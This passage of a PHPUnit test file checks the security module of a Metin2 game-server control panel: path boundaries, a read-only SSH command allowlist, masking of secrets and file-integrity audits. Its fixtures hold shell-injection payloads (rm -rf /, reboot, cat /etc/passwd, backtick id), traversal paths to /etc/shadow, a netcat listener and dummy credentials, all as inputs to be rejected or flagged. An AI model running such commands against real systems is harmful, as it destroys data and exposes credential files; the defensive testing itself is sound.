<?php
/*
 * Kontrol Merkezi — Faz K1: Koruma Altyapısı Testleri
 */
declare(strict_types=1);

namespace Tests;

use M2\Api;
use M2\Audit;
use M2\Config;
use M2\Db;
use M2\Http\ApiError;
use M2\Protection;
use M2\Servers;
use M2\Settings;
use M2\Ssh;
use M2\Users;
use PDO;
use PHPUnit\Framework\TestCase;

final class ProtectionTest extends TestCase
{
    private static ?PDO $sqlitePdo = null;

    private function getTestDb(): PDO
    {
        self::requireExtension('pdo_sqlite');
        @mkdir(Config::storage(), 0700, true);

        if (self::$sqlitePdo === null) {
            $pdo = new PDO('sqlite::memory:');
            $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
            $pdo->setAttribute(PDO::ATTR_DEFAULT_FETCH_MODE, PDO::FETCH_ASSOC);

            // Core tables for testing
            $pdo->exec('CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE NOT NULL,
                display_name TEXT NOT NULL,
                email TEXT NULL,
                avatar TEXT NULL,
                password_hash TEXT NOT NULL,
                role TEXT NOT NULL DEFAULT "viewer",
                is_active INTEGER NOT NULL DEFAULT 1,
                created_at INTEGER NOT NULL,
                updated_at INTEGER NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS servers (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT NOT NULL,
                host TEXT NOT NULL DEFAULT "127.0.0.1",
                port INTEGER NOT NULL DEFAULT 22,
                username TEXT NOT NULL DEFAULT "root",
                auth_type TEXT NOT NULL DEFAULT "key",
                secret_enc TEXT NULL,
                passphrase_enc TEXT NULL,
                host_key TEXT NULL,
                profile TEXT NULL,
                created_at INTEGER NOT NULL,
                updated_at INTEGER NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS settings (
                name TEXT PRIMARY KEY,
                value TEXT NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS audit_log (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NULL,
                username TEXT NULL,
                ip TEXT NULL,
                action TEXT NOT NULL,
                target TEXT NULL,
                details TEXT NULL,
                created_at INTEGER NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS task_runs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                task_id INTEGER NOT NULL,
                task_name TEXT NOT NULL,
                started_at INTEGER NOT NULL,
                finished_at INTEGER NOT NULL,
                status TEXT NOT NULL,
                output TEXT NULL,
                duration_ms INTEGER NOT NULL DEFAULT 0
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS scheduled_tasks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT NOT NULL,
                handler TEXT NOT NULL,
                active INTEGER NOT NULL DEFAULT 1,
                interval_sec INTEGER NOT NULL DEFAULT 60,
                last_run_at INTEGER NULL,
                last_status TEXT NULL,
                last_error TEXT NULL,
                error_count INTEGER NOT NULL DEFAULT 0,
                next_run_at INTEGER NOT NULL DEFAULT 0,
                created_at INTEGER NOT NULL,
                updated_at INTEGER NOT NULL
            )');

            // K1 Migration tables
            $pdo->exec('CREATE TABLE IF NOT EXISTS protected_paths (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL DEFAULT 1,
                path TEXT NOT NULL,
                path_type TEXT NOT NULL DEFAULT "file",
                is_recursive INTEGER NOT NULL DEFAULT 0,
                allow_read INTEGER NOT NULL DEFAULT 1,
                allow_write INTEGER NOT NULL DEFAULT 0,
                description TEXT NOT NULL DEFAULT "",
                created_at INTEGER NOT NULL,
                updated_at INTEGER NOT NULL,
                UNIQUE(tenant_id, server_id, path)
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS protection_findings (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                finding_id TEXT UNIQUE NOT NULL,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL DEFAULT 1,
                category TEXT NOT NULL,
                severity TEXT NOT NULL DEFAULT "info",
                target_path TEXT NOT NULL,
                check_name TEXT NOT NULL,
                title TEXT NOT NULL,
                message TEXT NOT NULL,
                evidence TEXT NULL,
                confidence TEXT NOT NULL DEFAULT "high",
                is_game_default INTEGER NOT NULL DEFAULT 0,
                risk_accepted INTEGER NOT NULL DEFAULT 0,
                accepted_by TEXT NULL,
                accepted_at INTEGER NULL,
                accepted_reason TEXT NULL,
                status TEXT NOT NULL DEFAULT "open",
                first_seen_at INTEGER NOT NULL,
                last_seen_at INTEGER NOT NULL,
                audit_history TEXT NULL,
                created_at INTEGER NOT NULL,
                updated_at INTEGER NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS protection_command_log (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL,
                user_id INTEGER NOT NULL,
                command_key TEXT NOT NULL,
                executed_command TEXT NOT NULL,
                status TEXT NOT NULL,
                output_snippet TEXT NULL,
                execution_time_ms INTEGER NOT NULL DEFAULT 0,
                created_at INTEGER NOT NULL
            )');

            // K2 Migration tables
            $pdo->exec('CREATE TABLE IF NOT EXISTS file_integrity_baselines (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL DEFAULT 1,
                path TEXT NOT NULL,
                sha256 TEXT NOT NULL,
                size INTEGER NOT NULL DEFAULT 0,
                file_type TEXT NOT NULL DEFAULT "regular",
                permissions TEXT NULL,
                status TEXT NOT NULL DEFAULT "pending_approval",
                approved_by TEXT NULL,
                approved_at INTEGER NULL,
                created_by TEXT NOT NULL,
                created_at INTEGER NOT NULL,
                updated_at INTEGER NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS file_integrity_scans (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL DEFAULT 1,
                path TEXT NOT NULL,
                scan_sha256 TEXT NULL,
                scan_size INTEGER NOT NULL DEFAULT 0,
                baseline_sha256 TEXT NULL,
                status TEXT NOT NULL,
                change_origin TEXT NOT NULL DEFAULT "none",
                operation_id TEXT NULL,
                details TEXT NULL,
                scanned_at INTEGER NOT NULL
            )');

            $pdo->exec('CREATE TABLE IF NOT EXISTS file_integrity_exceptions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL DEFAULT 1,
                path TEXT NOT NULL,
                reason TEXT NOT NULL,
                is_game_dynamic INTEGER NOT NULL DEFAULT 1,
                created_by TEXT NOT NULL,
                created_at INTEGER NOT NULL,
                UNIQUE(tenant_id, server_id, path)
            )');

            // K5 Migration table
            $pdo->exec('CREATE TABLE IF NOT EXISTS file_versions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tenant_id TEXT NOT NULL DEFAULT "default",
                server_id INTEGER NOT NULL DEFAULT 1,
                path TEXT NOT NULL,
                version_num INTEGER NOT NULL DEFAULT 1,
                sha256 TEXT NOT NULL,
                size INTEGER NOT NULL DEFAULT 0,
                content_enc TEXT NOT NULL,
                description TEXT NOT NULL DEFAULT "",
                created_by TEXT NOT NULL,
                created_at INTEGER NOT NULL
            )');

            self::$sqlitePdo = $pdo;
        }

        self::$sqlitePdo->exec('DELETE FROM users');
        self::$sqlitePdo->exec('DELETE FROM servers');
        self::$sqlitePdo->exec('DELETE FROM protected_paths');
        self::$sqlitePdo->exec('DELETE FROM protection_findings');
        self::$sqlitePdo->exec('DELETE FROM protection_command_log');
        self::$sqlitePdo->exec('DELETE FROM file_integrity_baselines');
        self::$sqlitePdo->exec('DELETE FROM file_integrity_scans');
        self::$sqlitePdo->exec('DELETE FROM file_integrity_exceptions');
        self::$sqlitePdo->exec('DELETE FROM file_versions');
        self::$sqlitePdo->exec('DELETE FROM file_integrity_exceptions');

        self::$sqlitePdo->exec("INSERT INTO servers (id, name, host, port, username, created_at, updated_at) VALUES (1, 'm2srv-01', '127.0.0.1', 22, 'root', strftime('%s','now'), strftime('%s','now'))");

        Db::use(self::$sqlitePdo);
        return self::$sqlitePdo;
    }

    public function tearDown(): void
    {
        Db::use(null);
    }

    /* ================================================================== 6.1 Korunan Yollar Testleri */

    public function testNormalizePathHandlesSlashesAndTraversal(): void
    {
        $this->assertSame('/usr/game/share/bin/game', Protection::normalizePath('//usr/game//share/bin/game'));
        $this->assertSame('/usr/game', Protection::normalizePath('/usr/game/cores/..'));
        $this->assertSame('/usr/game/share', Protection::normalizePath('/usr/game/cores/../share/.'));
        $this->assertSame('/', Protection::normalizePath('/'));
        $this->assertSame('/', Protection::normalizePath(''));
    }

    public function testValidatePathBoundaryRejectsTraversalAndSensitiveSystemFiles(): void
    {
        $tenant = 'default';
        $server = 1;

        // Path traversal
        $r1 = Protection::validatePathBoundary($tenant, $server, '/usr/game/../../etc/shadow');
        $this->assertFalse($r1['ok']);
        $this->assertTrue($r1['escaped']);

        // Null byte injection
        $r2 = Protection::validatePathBoundary($tenant, $server, "/usr/game/cores\0/secret");
        $this->assertFalse($r2['ok']);

        // System shadow / master.passwd
        $r3 = Protection::validatePathBoundary($tenant, $server, '/etc/master.passwd');
        $this->assertFalse($r3['ok']);

        // Normal legitimate path inside boundary
        $r4 = Protection::validatePathBoundary($tenant, $server, '/usr/game/share/bin/game');
        $this->assertTrue($r4['ok']);
        $this->assertFalse($r4['escaped']);
    }

    public function testValidatePathBoundaryDetectsSymlinkEscapes(): void
    {
        $tenant = 'default';
        $server = 1;

        // Symlink inside game directory pointing to outside /etc/shadow
        $res = Protection::validatePathBoundary($tenant, $server, '/usr/game/cores/channel1/leak_link', '/etc/shadow');
        $this->assertFalse($res['ok']);
        $this->assertTrue($res['escaped']);
        $this->assertStringContainsString('Sembolik bağ hedefi', $res['error']);

        // Symlink pointing to legitimate game binary
        $validSymlink = Protection::validatePathBoundary($tenant, $server, '/usr/game/cores/channel1/game', '/usr/game/share/bin/game');
        $this->assertTrue($validSymlink['ok']);
        $this->assertFalse($validSymlink['escaped']);
    }

    public function testProtectedPathsRegistryAndTenantIsolation(): void
    {
        $this->getTestDb();

        // 1. Ensure default paths are registered for tenant A / server 1
        Protection::ensureDefaultPaths('tenant_a', 1);
        $pathsA = Protection::listPaths('tenant_a', 1);
        $this->assertNotEmpty($pathsA);
        $this->assertTrue(count($pathsA) >= 5);

        // Verify tenant B has empty list until registered
        $pathsB = Db::all('SELECT * FROM protected_paths WHERE tenant_id = ? AND server_id = ?', ['tenant_b', 1]);
        $this->assertEmpty($pathsB);

        // 2. Custom path registration
        $custom = Protection::registerPath('tenant_a', 1, '/usr/game/custom_data', 'directory', true, 'Özel veri dizini');
        $this->assertSame('/usr/game/custom_data', $custom['path']);
        $this->assertTrue(Protection::isPathProtected('tenant_a', 1, '/usr/game/custom_data/items.txt'));

        // 3. Root directory cannot be registered alone
        try {
            Protection::registerPath('tenant_a', 1, '/', 'directory');
            $this->assertTrue(false, 'Root should be rejected');
        } catch (ApiError $e) {
            $this->assertStringContainsString('Kök dizin', $e->getMessage());
        }

        // 4. Remove path
        $deleted = Protection::removePath('tenant_a', 1, $custom['id']);
        $this->assertTrue($deleted);
        $this->assertFalse(Protection::isPathProtected('tenant_a', 1, '/usr/game/custom_data'));
    }

    /* ================================================================== 6.2 Yalnızca Okuyan Uzak Komut Katmanı Testleri */

    public function testReadOnlyCommandAllowlistRejectsUnregisteredCommands(): void
    {
        $this->getTestDb();
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Admin User'];

        // Mock SSH connection object
        $ssh = new class {
            public array $server = ['id' => 1, 'name' => 'm2srv-01'];
            public function run(string $cmd, int $timeout = 15): array {
                return ['out' => 'test output', 'code' => 0];
            }
        };

        try {
            // Attempt arbitrary or state-changing command
            Protection::executeReadOnly($ssh, 'default', 1, 'system_reboot', [], $actor);
            $this->assertTrue(false, 'Non-allowlisted command must be rejected');
        } catch (ApiError $e) {
            $this->assertStringContainsString('allowlist', $e->getMessage());
        }
    }

    public function testReadOnlyCommandRejectsShellMetacharactersAndInjection(): void
    {
        $this->getTestDb();
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Admin User'];

        $ssh = new class {
            public array $server = ['id' => 1, 'name' => 'm2srv-01'];
            public function run(string $cmd, int $timeout = 15): array {
                return ['out' => 'test output', 'code' => 0];
            }
        };

        $injectionPayloads = [
            '/usr/game/share; rm -rf /',
            '/usr/game/share && reboot',
            '/usr/game/share | cat /etc/passwd',
            '/usr/game/`id`',
            "/usr/game/share\nwhoami",
        ];

        foreach ($injectionPayloads as $payload) {
            try {
                Protection::executeReadOnly($ssh, 'default', 1, 'file_stat', ['path' => $payload], $actor);
                $this->assertTrue(false, "Payload '$payload' should have been rejected");
            } catch (ApiError $e) {
                $this->assertTrue(
                    str_contains($e->getMessage(), 'shell metakarakteri') ||
                    str_contains($e->getMessage(), 'Parametre formatı') ||
                    str_contains($e->getMessage(), 'Path traversal')
                );
            }
        }
    }

    public function testReadOnlyCommandServerBoundaryIsolation(): void
    {
        $this->getTestDb();
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Admin User'];

        // Server in SSH is server 2, but request targets server 1
        $ssh = new class {
            public array $server = ['id' => 2, 'name' => 'm2srv-02'];
            public function run(string $cmd, int $timeout = 15): array {
                return ['out' => '', 'code' => 0];
            }
        };

        try {
            Protection::executeReadOnly($ssh, 'default', 2, 'file_stat', ['path' => '/usr/game'], $actor);
            $this->assertTrue(false, 'Cross-server command execution must be rejected');
        } catch (ApiError $e) {
            $this->assertStringContainsString('Erişim sınırı ihlali', $e->getMessage());
        }
    }

    public function testReadOnlyCommandExecutionAndAuditLogging(): void
    {
        $this->getTestDb();
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Admin User'];

        $ssh = new class {
            public array $server = ['id' => 1, 'name' => 'm2srv-01'];
            public string $captured = '';
            public function run(string $cmd, int $timeout = 15): array {
                $this->captured = $cmd;
                return ['out' => '-rwxrwxrwx 1 root wheel 15420000 Oct 28 03:00 /usr/game/share/bin/game', 'code' => 0];
            }
        };

        $res = Protection::executeReadOnly($ssh, 'default', 1, 'file_stat', ['path' => '/usr/game/share/bin/game'], $actor);
        $this->assertSame('success', $res['status']);
        $this->assertStringContainsString('stat', $ssh->captured);
        $this->assertStringContainsString("'/usr/game/share/bin/game'", $ssh->captured);

        // Verify command logged to protection_command_log
        $log = Db::one('SELECT * FROM protection_command_log ORDER BY id DESC LIMIT 1');
        $this->assertNotNull($log);
        $this->assertSame('file_stat', $log['command_key']);
        $this->assertSame('success', $log['status']);
    }

    /* ================================================================== 6.3 Bulgu Tablosu & Maskeleme Testleri */

    public function testMaskSensitiveEvidence(): void
    {
        // 1. Password in text
        $rawPass = 'mysql_pass: "super_secret_12345"';
        $maskedPass = Protection::maskSensitiveEvidence($rawPass);
        $this->assertStringNotContainsString('super_secret_12345', $maskedPass);
        $this->assertStringContainsString('****', $maskedPass);

        // 2. Private key
        $rawKey = "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn\n-----END OPENSSH PRIVATE KEY-----";
        $maskedKey = Protection::maskSensitiveEvidence($rawKey);
        $this->assertStringContainsString('MASKELENDİ: ÖZEL ANAHTAR', $maskedKey);
        $this->assertStringNotContainsString('b3BlbnNzaC1rZXktdjE', $maskedKey);

        // 3. Bcrypt password hash
        $rawHash = 'User hash is $2y$10$abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqr';
        $maskedHash = Protection::maskSensitiveEvidence($rawHash);
        $this->assertStringContainsString('HASH_MASKED', $maskedHash);
        $this->assertStringNotContainsString('1234567890', $maskedHash);
    }

    public function testFindingsLifecycleAndRiskAcceptance(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;

        // 1. Record finding for Metin2 chmod 777
        $f = Protection::recordFinding($tenant, $server, [
            'category' => 'permissions',
            'severity' => 'high',
            'target_path' => '/usr/game/share/bin/game',
            'check_name' => 'binary_permissions',
            'title' => 'Genişletilmiş Dosya İzni (chmod 777)',
            'message' => 'Game binary 777 izinlerine sahip. Metin2 sunucu işleyişi gereği bu izin kullanılır.',
            'evidence' => 'stat mode: 0777, password=secret_token_12345',
            'confidence' => 'high',
            'is_game_default' => true,
        ]);

        $findingId = $f['finding_id'];
        $this->assertNotEmpty($findingId);

        // Verify evidence is masked
        $saved = Protection::getFinding($tenant, $server, $findingId);
        $this->assertNotNull($saved);
        $this->assertSame('open', $saved['status']);
        $this->assertSame(1, (int) $saved['is_game_default']);
        $this->assertStringNotContainsString('secret_token_12345', $saved['evidence']);

        // 2. Reject risk acceptance without valid reason
        try {
            Protection::acceptRisk($tenant, $server, $findingId, 'Ozan', '');
            $this->assertTrue(false, 'Empty reason must be rejected');
        } catch (ApiError $e) {
            $this->assertStringContainsString('gerekçe', $e->getMessage());
        }

        // 3. Accept risk with valid reason
        $acceptRes = Protection::acceptRisk($tenant, $server, $findingId, 'Ozan', 'Metin2 sunucu kanalları ve çalıştırma betikleri için 777 zorunludur.', true);
        $this->assertTrue($acceptRes['ok']);
        $this->assertSame('accepted', $acceptRes['status']);

        // 4. Verify accepted status, audit log and details
        $updated = Protection::getFinding($tenant, $server, $findingId);
        $this->assertSame('accepted', $updated['status']);
        $this->assertSame(1, (int) $updated['risk_accepted']);
        $this->assertSame('Ozan', $updated['accepted_by']);
        $this->assertNotEmpty($updated['accepted_at']);
        $this->assertStringContainsString('çalıştırma betikleri', $updated['accepted_reason']);
        $this->assertCount(2, $updated['audit_history']); // detected + accept_risk

        // 5. Summary metrics
        $sum = Protection::summary($tenant, $server);
        $this->assertSame(1, $sum['total']);
        $this->assertSame(0, $sum['open']);
        $this->assertSame(1, $sum['accepted']);
        $this->assertSame(1, $sum['game_defaults']);

        // 6. Resolve finding
        $resolveRes = Protection::resolveFinding($tenant, $server, $findingId, 'Ozan', 'Gözden geçirildi');
        $this->assertTrue($resolveRes['ok']);
        $resolved = Protection::getFinding($tenant, $server, $findingId);
        $this->assertSame('resolved', $resolved['status']);
    }

    public function testTenantIsolationOnFindings(): void
    {
        $this->getTestDb();

        // Finding in Tenant A
        Protection::recordFinding('tenant_alpha', 1, [
            'category' => 'config',
            'severity' => 'medium',
            'target_path' => '/usr/game/CONFIG',
            'check_name' => 'config_audit',
            'title' => 'Tenant Alpha Bulgu',
            'message' => 'Detay',
        ]);

        // Finding in Tenant B
        Protection::recordFinding('tenant_beta', 1, [
            'category' => 'config',
            'severity' => 'low',
            'target_path' => '/usr/game/CONFIG',
            'check_name' => 'config_audit',
            'title' => 'Tenant Beta Bulgu',
            'message' => 'Detay',
        ]);

        $listAlpha = Protection::listFindings('tenant_alpha', 1);
        $this->assertCount(1, $listAlpha);
        $this->assertSame('Tenant Alpha Bulgu', $listAlpha[0]['title']);

        $listBeta = Protection::listFindings('tenant_beta', 1);
        $this->assertCount(1, $listBeta);
        $this->assertSame('Tenant Beta Bulgu', $listBeta[0]['title']);

        // Cross-tenant get finding returns null
        $cross = Protection::getFinding('tenant_alpha', 1, $listBeta[0]['finding_id']);
        $this->assertNull($cross);
    }

    public function testProtectionRoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k1Routes = [
            'GET protection/summary',
            'GET protection/paths',
            'POST protection/paths/add',
            'POST protection/paths/delete',
            'GET protection/findings',
            'GET protection/finding',
            'POST protection/findings/accept-risk',
            'POST protection/findings/resolve',
            'POST protection/exec-readonly',
        ];

        foreach ($k1Routes as $r) {
            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }

    public function testIntegrityBaselineCreationAndApproval(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;

        // 1. Create baseline - defaults to pending_approval (never auto-trusted)
        $sha = hash('sha256', 'dummy game binary content');
        $b = Protection::createBaseline($tenant, $server, '/usr/game/share/bin/game', $sha, 1024000, 'executable', '0777', 'Ozan');
        $this->assertSame('pending_approval', $b['status']);
        $this->assertSame('/usr/game/share/bin/game', $b['path']);

        // Cannot find approved baseline yet
        $approvedBefore = Protection::getApprovedBaseline($tenant, $server, '/usr/game/share/bin/game');
        $this->assertNull($approvedBefore);

        // 2. Approve baseline with authorized user
        $appRes = Protection::approveBaseline($tenant, $server, $b['id'], 'SecurityLead');
        $this->assertTrue($appRes['ok']);
        $this->assertSame('approved', $appRes['status']);

        $approvedAfter = Protection::getApprovedBaseline($tenant, $server, '/usr/game/share/bin/game');
        $this->assertNotNull($approvedAfter);
        $this->assertSame('SecurityLead', $approvedAfter['approved_by']);
        $this->assertSame($sha, $approvedAfter['sha256']);

        // 3. Superseding old baseline when new one is approved
        $newSha = hash('sha256', 'updated game binary content');
        $b2 = Protection::createBaseline($tenant, $server, '/usr/game/share/bin/game', $newSha, 1025000, 'executable', '0777', 'DevUser');
        $this->assertSame('pending_approval', $b2['status']);

        Protection::approveBaseline($tenant, $server, $b2['id'], 'SecurityLead');
        $latest = Protection::getApprovedBaseline($tenant, $server, '/usr/game/share/bin/game');
        $this->assertSame($b2['id'], (int) $latest['id']);
        $this->assertSame($newSha, $latest['sha256']);
    }

    public function testIntegrityChangeOriginAttribution(): void
    {
        $this->getTestDb();
        $path = '/usr/game/share/bin/game';
        $now = time();

        // 1. Without panel audit log: must be unknown_origin (no guessing)
        $origin1 = Protection::determineChangeOrigin($path, $now);
        $this->assertSame('unknown_origin', $origin1['origin']);
        $this->assertNull($origin1['actor']);

        // 2. When panel operation exists in audit log: must attribute to panel_operation
        Audit::log('build.deploy', ['username' => 'DeployerAdmin', 'display_name' => 'DeployerAdmin', 'ip' => '127.0.0.1'], $path);
        $origin2 = Protection::determineChangeOrigin($path, $now);
        $this->assertSame('panel_operation', $origin2['origin']);
        $this->assertSame('DeployerAdmin', $origin2['actor']);
        $this->assertSame('build.deploy', $origin2['operation']);
    }

    public function testIntegrityExceptionsAndVerification(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        // Add game dynamic exception
        $exc = Protection::addException($tenant, $server, '/usr/game/cores/core1/syserr', 'Oyun çalışma logları dinamiktir', 'Ozan', true);
        $this->assertSame('/usr/game/cores/core1/syserr', $exc['path']);
        $this->assertTrue(Protection::isPathExcepted($tenant, $server, '/usr/game/cores/core1/syserr'));

        // Mock SSH with changed hash
        $mockSsh = new class {
            public function run(string $cmd, float $timeout = 0): array {
                if (str_contains($cmd, 'sha256')) {
                    return ['output' => "modified_hash_1234567890abcdef  /usr/game/share/bin/game\n", 'code' => 0];
                }
                return ['output' => "-rwxrwxrwx 1 root wheel 1024000 Oct 28 10:00 /usr/game/share/bin/game\n", 'code' => 0];
            }
        };

        // Create and approve baseline
        $originalSha = 'original_hash_1234567890abcdef';
        $b = Protection::createBaseline($tenant, $server, '/usr/game/share/bin/game', $originalSha, 1024000, 'executable', '0777', 'Ozan');
        Protection::approveBaseline($tenant, $server, $b['id'], 'Ozan');

        // Run integrity verification - discovers mismatch
        $verifyRes = Protection::verifyIntegrity($mockSsh, $tenant, $server, '/usr/game/share/bin/game', $actor);
        $this->assertSame('changed', $verifyRes['status']);
        $this->assertNotNull($verifyRes['finding']);
        $this->assertFalse($verifyRes['is_excepted']);

        // Check finding was recorded
        $findings = Protection::listFindings($tenant, $server, ['category' => 'integrity']);
        $this->assertNotEmpty($findings);
        $this->assertSame('file_integrity_mismatch', $findings[0]['check_name']);

        // Verify exception suppresses finding
        $mockSshSyserr = new class {
            public function run(string $cmd, float $timeout = 0): array {
                return ['output' => "dynamichash99999999999  /usr/game/cores/core1/syserr\n", 'code' => 0];
            }
        };
        $bSyserr = Protection::createBaseline($tenant, $server, '/usr/game/cores/core1/syserr', 'oldhash111', 500, 'regular', '0777', 'Ozan');
        Protection::approveBaseline($tenant, $server, $bSyserr['id'], 'Ozan');

        $verifyExc = Protection::verifyIntegrity($mockSshSyserr, $tenant, $server, '/usr/game/cores/core1/syserr', $actor);
        $this->assertSame('changed', $verifyExc['status']);
        $this->assertTrue($verifyExc['is_excepted']);
        $this->assertNull($verifyExc['finding'], 'Excepted dynamic file must not generate security finding');
    }

    public function testIntegrityRoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k2Routes = [
            'GET integrity/baselines',
            'POST integrity/baselines/create',
            'POST integrity/baselines/approve',
            'POST integrity/verify',
            'GET integrity/exceptions',
            'POST integrity/exceptions/add',
            'POST integrity/exceptions/delete',
        ];

        foreach ($k2Routes as $r) {
            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }

    /* ================================================================== K3 Tests */

    public function testPermissionsAuditDetectsChmod777AsGameDefaultAndDoesNotChangeFiles(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        Protection::registerPath($tenant, $server, '/usr/game/share/bin/game', 'file', false, 'Game binary');

        // Mock SSH returns chmod 777 mode
        $mockSsh = new class {
            public array $executedCommands = [];
            public function run(string $cmd, float $timeout = 0): array {
                $this->executedCommands[] = $cmd;
                return ['out' => "-rwxrwxrwx 1 root wheel 1024000 Oct 28 10:00 /usr/game/share/bin/game\n", 'code' => 0];
            }
        };

        $res = Protection::auditPermissions($mockSsh, $tenant, $server, $actor);
        $this->assertSame(1, $res['audited_count']);
        $this->assertSame(1, $res['findings_count']);

        // Check finding details
        $f = $res['findings'][0];
        $saved = Protection::getFinding($tenant, $server, $f['finding_id']);
        $this->assertNotNull($saved);
        $this->assertSame(1, (int) $saved['is_game_default'], 'Metin2 777 permission must be identified as is_game_default');
        $this->assertSame('low', $saved['severity']);
        $this->assertSame('extended_permissions_777', $saved['check_name']);

        // Check that NO chmod, chown or destructive command was executed
        foreach ($mockSsh->executedCommands as $cmd) {
            $this->assertStringNotContainsString('chmod', $cmd);
            $this->assertStringNotContainsString('chown', $cmd);
            $this->assertStringNotContainsString('rm ', $cmd);
        }
    }

    public function testListeningPortsAuditMapsMetin2ServicesAndIdentifiesUnknownPorts(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        // Mock SSH returns standard Metin2 ports + 1 unknown suspicious port
        $mockSsh = new class {
            public function run(string $cmd, float $timeout = 0): array {
                $sockstatOutput = <<<TXT
root     sshd       1234  tcp4   *:22                  *:*
root     db_cache   2001  tcp4   *:13000               *:*
root     auth       2002  tcp4   *:11002               *:*
root     game       2003  tcp4   *:13001               *:*
root     mysqld     2004  tcp4   127.0.0.1:3306        *:*
nobody   nc         9999  tcp4   *:44444               *:*
TXT;
                return ['out' => $sockstatOutput, 'code' => 0];
            }
        };

        $res = Protection::auditListeningPorts($mockSsh, $tenant, $server, $actor);
        $this->assertCount(6, $res['detected_ports']);
        $this->assertSame(1, $res['unexpected_count'], 'Only unknown port 44444 should be flagged as unexpected');

        // Check that findings only contain the unexpected port
        $findings = $res['findings'];
        $this->assertCount(1, $findings);
        $saved = Protection::getFinding($tenant, $server, $findings[0]['finding_id']);
        $this->assertNotNull($saved);
        $this->assertSame('/network/port:44444', $saved['target_path']);
        $this->assertSame('network', $saved['category']);
    }

    public function testWebSecretsAuditFlagsExposedSensitiveFilesAndMasksEvidence(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        $mockSsh = new class {
            public function run(string $cmd, float $timeout = 0): array {
                if (str_contains($cmd, 'file_stat') || str_contains($cmd, 'stat -')) {
                    if (str_contains($cmd, '.env')) {
                        return ['out' => "-rw-r--r-- 1 root wheel 500 Oct 28 10:00 /usr/local/www/.env\n", 'code' => 0];
                    }
                    return ['out' => "Hata: stat failed\n", 'code' => 1];
                }
                if (str_contains($cmd, 'head -')) {
                    return ['out' => "APP_ENV=production\nDB_PASSWORD=SuperSecretPass999\nAPP_KEY=secret_key_123456\n", 'code' => 0];
                }
                return ['out' => '', 'code' => 0];
            }
        };

        $res = Protection::auditWebSecrets($mockSsh, $tenant, $server, '/usr/local/www', $actor);
        $this->assertSame(1, $res['exposed_count']);
        $this->assertCount(1, $res['findings']);

        $f = $res['findings'][0];
        $saved = Protection::getFinding($tenant, $server, $f['finding_id']);
        $this->assertNotNull($saved);
        $this->assertSame('critical', $saved['severity']);
        $this->assertSame('secrets', $saved['category']);
        $this->assertStringContainsString('/usr/local/www/.env', $saved['target_path']);

        // Check evidence is masked
        $this->assertStringNotContainsString('SuperSecretPass999', $saved['evidence']);
        $this->assertStringContainsString('****', $saved['evidence']);
    }

    public function testK3RoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k3Routes = [
            'POST protection/audit/permissions',
            'POST protection/audit/ports',
            'POST protection/audit/secrets',
        ];

        foreach ($k3Routes as $r) {
